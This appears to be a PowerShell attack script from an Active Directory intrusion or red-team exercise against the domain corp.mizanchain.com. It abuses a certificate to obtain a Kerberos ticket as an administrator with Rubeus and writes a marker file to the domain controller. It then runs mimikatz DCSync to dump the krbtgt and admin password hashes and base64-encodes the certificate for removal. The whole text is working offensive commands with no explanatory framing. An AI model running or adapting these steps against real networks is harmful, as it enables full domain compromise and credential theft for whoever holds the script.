$ErrorActionPreference='Continue'
"=== SAN"; & certutil -dump C:\Temp\ad.pem 2>&1 | Select-String -Pattern 'Subject:|UPN|Template|NotAfter|adm\.r\.cruz|Key Usages' | % { $_.Line }
"=== PURGE"; klist purge 2>&1 | Out-String
"=== ASKTGT"
& C:\Temp\Rubeus.exe asktgt /user:adm.r.cruz /certificate:C:\Temp\ad.pfx /password:<PFX file password> /domain:corp.mizanchain.com /dc:10.10.1.10 /outfile:C:\Temp\ad.kirbi /ptt /nowrap 2>&1 | Select-String -Pattern 'Action|Base64|LUID|ServiceName|UserName|EndTime|RenewTime|Ticket|STATUS|error|\[!\]' | % { $_.Line }
"=== KLIST_ADM"; klist 2>&1 | Select-String -Pattern 'adm\.r\.cruz|krbtgt' | % { $_.Line }
"=== SVC_TGS"; & C:\Temp\Rubeus.exe klist /service:cifs/dc01.corp.mizanchain.com 2>&1 | Select-String -Pattern 'Client|Server|Ticket|adm\.r\.cruz' | % { $_.Line }
"=== MARKER"
Remove-Item \\dc01\C$\Windows\Temp\artex_esc1_marker.txt -ErrorAction SilentlyContinue
"ARTEX-ESC1-PKINIT " + (Get-Date -Format o) + " host=" + $env:COMPUTERNAME | Out-File -Encoding ascii \\dc01\C$\Windows\Temp\artex_esc1_marker.txt
"mk_rc=$LASTEXITCODE"; Get-Content \\dc01\C$\Windows\Temp\artex_esc1_marker.txt
"=== DCSYNC_KRBTGT"
& C:\Temp\mk.exe "privilege::debug" "lsadump::dcsync /domain:corp.mizanchain.com /dc:dc01.corp.mizanchain.com /user:krbtgt /authticket:C:\Temp\ad.kirbi" "exit" 2>&1 | Select-String -Pattern 'SAM Username|Object RID|Object Security|NTLM|SHA1|aes256_hmac|Credentials|Kerberos|error|Using' | % { $_.Line }
"=== DCSYNC_DA"
& C:\Temp\mk.exe "privilege::debug" "lsadump::dcsync /domain:corp.mizanchain.com /dc:dc01.corp.mizanchain.com /user:adm.r.cruz /authticket:C:\Temp\ad.kirbi" "exit" 2>&1 | Select-String -Pattern 'SAM Username|Object RID|NTLM|SHA1|aes256_hmac' | % { $_.Line }
"=== PEMB64"
[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Temp\ad.pem'))